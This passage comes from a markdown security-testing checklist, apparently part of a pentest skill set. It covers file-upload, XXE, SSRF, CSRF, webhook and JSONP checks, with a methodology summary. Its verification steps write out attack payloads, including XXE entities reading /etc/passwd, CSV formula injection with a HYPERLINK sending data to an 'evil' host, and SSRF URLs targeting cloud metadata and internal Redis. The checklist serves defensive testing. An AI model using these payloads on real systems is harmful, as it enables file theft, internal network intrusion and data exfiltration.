| Office / OOXML / PDF uploads are re-packaged and inspected: XML validity + stripping of dangerous nodes (DDE, macros, external links) | A docx is really a ZIP; re-packaging with injected malicious XML bypasses surface validation | Unzip the `.docx`, modify `[Content_Types].xml` to inject external entities / DDE, re-package, and upload |
| XML / DTD / SVG uploads use a dedicated parser with external entities disabled | Otherwise it is an XXE upload | Upload an SVG / docx containing `<!ENTITY x SYSTEM "file:///etc/passwd">` and inspect the response or out-of-band logs |
| Decompression endpoints must cap the expanded size of each file and block zip bombs | 1KB → 1GB DoS | Upload a compression bomb such as `42.zip` and monitor server CPU/disk |
| CSV / XLSX content is filtered for formula injection (leading =, +, -, @) | `=SYSTEM("calc")` executes in an Excel macro environment | Submit `=cmd|'/c calc'!A1`, `=HYPERLINK("http://evil/?"&A1, "click")` and observe the downloader's actual behavior |
| High-concurrency uploads have no "in progress" window that bypasses AV scanning or cleanup | Under high concurrency AV cannot scan in time and the malicious file is briefly accessible | Upload the same malicious file concurrently with Burp Intruder and request the URL concurrently to see whether the execution window is caught |
| Upload endpoints are also subject to rate limits and authentication | Internal/backend uploads are the main webshell path | Delete the cookie / use a low-privilege account to attempt an upload and check whether it is rejected |

Reference: SKILL.md §11.8, `upload-insecure-files` skill.

---

## 17. CSRF / SSRF / XXE / Out-of-Band / Network-Layer Logic

| Item | why | verify |
|---|---|---|
| XML parsers disable external entities / DTD loading / parameter entities | Otherwise one line `<!ENTITY x SYSTEM "file:///etc/passwd">` gives arbitrary file read | Inject XML containing `<!DOCTYPE>` and a `SYSTEM` entity into the body and check whether `/etc/passwd` is returned |
| Blind XXE: out-of-band channels are still checked when the response does not echo | No echo ≠ no vulnerability; OOB still exfiltrates data | Configure a DTD in Burp Collaborator / DNSLog, build a parameter entity → monitor whether the target calls out |
| Any "import URL / fetch image / webhook callback / preview link" endpoint disables the `file://` / `gopher://` / `dict://` / `jar://` / `php://` protocols | Otherwise the full SSRF set: local file read, internal network attacks, command execution | Change the URL to `file:///etc/passwd`, `gopher://127.0.0.1:6379/_INFO`, `http://169.254.169.254/` and inspect the response or out-of-band traffic |
| URL input is "DNS-resolved and then validated after resolution"; resolution to internal IPs / reserved ranges is blocked | String matching alone is bypassed by DNS rebinding or `127.0.0.1.nip.io` | Send SSRF to `http://attacker.tld` (A record pointing at 169.254.169.254) and redirect to the internal network to see whether it connects |
| Redirect-followed URLs also go through SSRF validation; "first hop valid → 302 → internal" must not work | Most SSRF works through a 302 stepping stone | The attacker domain returns `302 Location: http://127.0.0.1:8500/`; check whether the target follows it |
| State-changing endpoints (payment, withdrawal, password change, email change, data deletion) have all three: Anti-CSRF Token + SameSite + Origin/Referer | Missing any one lets a malicious page trigger them silently | Write an attacker.html with an auto-submitting form pointing at the target endpoint; visit it from a logged-in browser and check whether it triggers |
| Webhook / payment callback / third-party notification endpoints validate signature + timestamp + source IP allowlist | Otherwise payment success notifications can be forged locally | Capture a real callback request, modify the order number/amount locally, POST it directly to the callback URL, and check the order status |
| JSONP callbacks and cross-origin read endpoints do not return sensitive user data | JSONP can be pulled cross-origin with `<script>` → bypasses SOP | On the attacker page use `<script src="https://target/api/jsonp?cb=x">` and check whether user data is obtained |
| Outbound requests follow an "allowlist + egress firewall" policy | Internal assets can otherwise be reached for cloud metadata / internal middleware | Probe cloud metadata with `http://169.254.169.254/latest/meta-data/` (AWS) / `http://metadata.google.internal/` |
| Routine blind-vulnerability testing uses an out-of-band platform as standard (DNSLog / Collaborator / interactsh) | Relying only on echo misses blind spots | Embed a random subdomain in the injected payload and monitor whether that domain is resolved |

Reference: SKILL.md §11.9.

---

## 15. Methodology Summary / Retest Cadence

Run at least two rounds per project:

1. **Round 1**: work through sections 0–14 top to bottom, try every item, tick them off mechanically.
2. **Round 2**: take everything flagged red in round 1 (suspected vulnerabilities) through the [METHODOLOGY.md §6.1 three follow-up questions](./METHODOLOGY.md), and run business-side verification for each (did VIP actually increase? was someone else's money actually debited? was data actually returned that should not have been?).

When reporting, sort by "business impact > technical detail": financial loss / account takeover / privacy leak → broken access control / information disclosure → DoS / UX defects.

---

## References

- [METHODOLOGY.md](./METHODOLOGY.md) — five-phase methodology / one-page decision tree
- [SKILL.md](./SKILL.md) — business logic vulnerability attack playbook
- [SCENARIOS.md](./SCENARIOS.md) — detailed scenarios for payment / race condition / password recovery / enumeration / upload
- Distilled source material (external): business logic vulnerability PDF courseware / business logic vulnerability checklist courseware / business logic vulnerability audit course recordings / 2022 business logic vulnerability special-topic course
